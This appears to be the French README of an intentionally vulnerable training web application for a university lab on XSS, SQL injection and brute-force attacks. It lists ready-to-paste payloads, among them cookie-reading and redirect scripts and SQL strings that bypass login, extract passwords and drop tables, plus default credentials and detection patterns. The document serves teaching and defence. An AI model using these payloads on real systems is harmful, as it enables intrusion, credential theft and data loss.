# TP Sécurité des Applications Web

Application web intentionnellement vulnérable pour l'apprentissage de la sécurité des applications.

## 🎯 Objectifs du TP

### Partie I - Injection XSS (Cross-Site Scripting)
- Identifier et exploiter des vulnérabilités XSS
- Voler des cookies de session
- Rediriger vers des sites malveillants  
- Analyser les logs pour détecter les tentatives d'attaques

### Partie II - Injection SQL
- Exploiter des formulaires vulnérables aux injections SQL
- Extraire des données sensibles de la base
- Contourner l'authentification
- Étudier les conséquences potentielles

### Partie III - Attaques par Force Brute
- Tester les mécanismes de protection existants
- Analyser les systèmes de limitation et blocage
- Étudier les logs de sécurité

## 🚀 Installation et Lancement

### Prérequis
- Python 3.7 ou plus récent
- pip (gestionnaire de paquets Python)

### Installation
```bash
# Installer les dépendances
pip install -r requirements.txt

# Lancer l'application
python app.py
```

### Accès
- **URL**: http://localhost:5000
- **Admin**: admin / admin123
- **Utilisateur**: user1 / password

## 📚 Structure de l'Application

```
/                   # Page d'accueil avec liste des articles
/login             # Authentification (vulnérable SQL injection)
/article/<id>      # Détail article avec commentaires (vulnérable XSS)
/search            # Recherche d'articles (vulnérable XSS)
/admin             # Panel administrateur
/user_lookup       # Recherche utilisateur (vulnérable SQL injection)
/logs              # Consultation des logs de sécurité
```

## 🎯 Exercices Pratiques

### XSS (Cross-Site Scripting)

**Dans les commentaires d'articles, testez :**
```html
<script>alert('XSS Réussi!')</script>
<img src="x" onerror="alert('XSS via image')">
<svg onload="alert('XSS via SVG')">
<script>alert(document.cookie)</script>
```

**Dans la recherche, testez :**
```html
<script>window.location='https://malicious-site.com'</script>
"><svg onload=alert('XSS')>
```

### Injection SQL

**Dans la connexion, testez :**
```sql
admin' OR '1'='1' --
admin'; DROP TABLE users; --
' UNION SELECT 1,username,password FROM users --
```

**Dans la recherche utilisateur, testez :**
```sql
1 OR 1=1
1 UNION SELECT id,username,password FROM users
1; DROP TABLE users; --
1 UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'
```

### Force Brute

**Test de protection :**
1. Tentez de vous connecter 5 fois avec de mauvais identifiants
2. Observez le blocage automatique de votre IP
3. Consultez les logs pour voir l'enregistrement des tentatives

## 📊 Fonctionnalités de Sécurité

### Détection Automatique
- **Patterns XSS** : `<script>`, `javascript:`, `onerror=`, `onload=`, `alert(`, `document.cookie`
- **Patterns SQL** : `union`, `select`, `drop`, `delete`, `update`, `insert`, `--`, `;`

### Protection Force Brute
- **Limite** : 5 tentatives échouées par IP en 15 minutes
- **Blocage** : 30 minutes pour les IPs suspectes
- **Logging** : Enregistrement détaillé de toutes les tentatives

### Logging de Sécurité
- Tentatives de connexion (succès/échec)
- Détection de patterns malveillants
- Adresses IP suspectes
- Erreurs SQL générées par injections

## ⚠️ Avertissements

> **ATTENTION** : Cette application contient des vulnérabilités intentionnelles à des fins pédagogiques uniquement.
> 
> - Ne jamais déployer en production
> - Utiliser uniquement dans un environnement isolé
> - Destiné exclusivement à l'apprentissage de la sécurité

## 🛡️ Mesures de Protection (non implémentées)

### Pour XSS :
- Échappement de tous les inputs utilisateur
- Content Security Policy (CSP)
- Validation côté serveur et client
- Cookies avec flag HTTPOnly

### Pour Injection SQL :
- Requêtes préparées avec paramètres
- Validation stricte des inputs
- Principe du moindre privilège
- ORM avec protection intégrée

### Pour Force Brute :
- CAPTCHA après tentatives échouées
- Authentification à deux facteurs
- Monitoring en temps réel
- Blocage progressif (backoff exponentiel)

## 📖 Ressources Supplémentaires

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Cheat Sheets](https://cheatsheetseries.owasp.org/)
- [PortSwigger Web Security](https://portswigger.net/web-security)
- [SANS Secure Coding](https://www.sans.org/white-papers/2582/)

## 🎓 Travail à Rendre

1. **Rapport d'analyse** des vulnérabilités découvertes
2. **Propositions de correction** pour chaque faille
3. **Analyse des logs** générés pendant vos tests
4. **Implémentation** d'au moins une protection
5. **Démonstration** des attaques réussies
